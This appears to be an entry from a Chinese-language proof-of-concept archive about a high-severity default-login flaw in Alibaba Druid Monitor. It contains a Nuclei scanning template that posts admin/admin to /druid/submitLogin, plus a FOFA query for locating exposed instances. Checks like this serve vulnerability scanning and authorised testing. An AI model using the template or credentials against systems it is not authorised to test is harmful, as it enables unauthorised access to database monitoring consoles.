---
title: 'druid-default-login: Alibaba Druid Monitor Default Login'
cve: ''
severity: 高危
type: ''
vendor: 阿里云
product: Alibaba Druid Monitor
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/druid/druid-default-login.yaml
biupoc_url: https://poc.biu.life/ti/BrD65nAIsOtkRBwq_PyTXWhYyaZw0Y2CtFb7uigbZCuTwfk51Mo6rBVF3iRmzzdRcgS-L0rOPbAtxdM3W1MjC90BVYLs95fN
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/druid/druid-default-login.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/druid-default-login-2.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/druid-default-login-1.yaml
- https://github.com/jeecgboot/JeecgBoot/issues/9614
- https://github.com/alibaba/druid/wiki/FAQ
- https://github.com/alibaba/druid/blob/master/druid-admin/README.md
- https://jxausea.medium.com/spring-boot-integrated-druid-quick-start-demo-90601a94787c
---

# druid-default-login: Alibaba Druid Monitor Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BrD65nAIsOtkRBwq_PyTXWhYyaZw0Y2CtFb7uigbZCuTwfk51Mo6rBVF3iRmzzdRcgS-L0rOPbAtxdM3W1MjC90BVYLs95fN) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Alibaba Druid Monitor
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Alibaba Druid Monitor default login information (admin/admin) was discovered.

## PoC

```yaml
id: druid-default-login

info:
  name: Alibaba Druid Monitor Default Login
  author: pikpikcu,j4vaovo
  severity: high
  description: Alibaba Druid Monitor default login information (admin/admin) was discovered.
  classification:
    cwe-id: CWE-798
  metadata:
    max-request: 2
    fofa-query: title="druid monitor"
  tags: druid,alibaba,default-login,vuln
flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /druid/submitLogin HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        internal: true
        words:
          - 'error'

  - raw:
      - |
        POST /druid/submitLogin HTTP/1.1
        Host: {{Hostname}}

        loginUsername={{username}}&loginPassword={{password}}

    payloads:
      username:
        - admin
      password:
        - admin
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: regex
        regex:
          - "^success$"
# digest: 490a00463044022023bc3c45abb246c4a466a0bc0bf6d833b580caf05ff8225e317b39c6be23a49502206fe31116ede1c9dc9e6ab3499dd9690c31e78fa3d5b1d6b4c46975512044d51b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_druid-default-login-alibaba-druid-monitor-default-login.yaml`](../../pocs/2025/2025_druid-default-login-alibaba-druid-monitor-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/druid/druid-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/druid/druid-default-login.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/druid-default-login-2.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/druid-default-login-1.yaml
- https://github.com/jeecgboot/JeecgBoot/issues/9614
- https://github.com/alibaba/druid/wiki/FAQ
- https://github.com/alibaba/druid/blob/master/druid-admin/README.md
- https://jxausea.medium.com/spring-boot-integrated-druid-quick-start-demo-90601a94787c
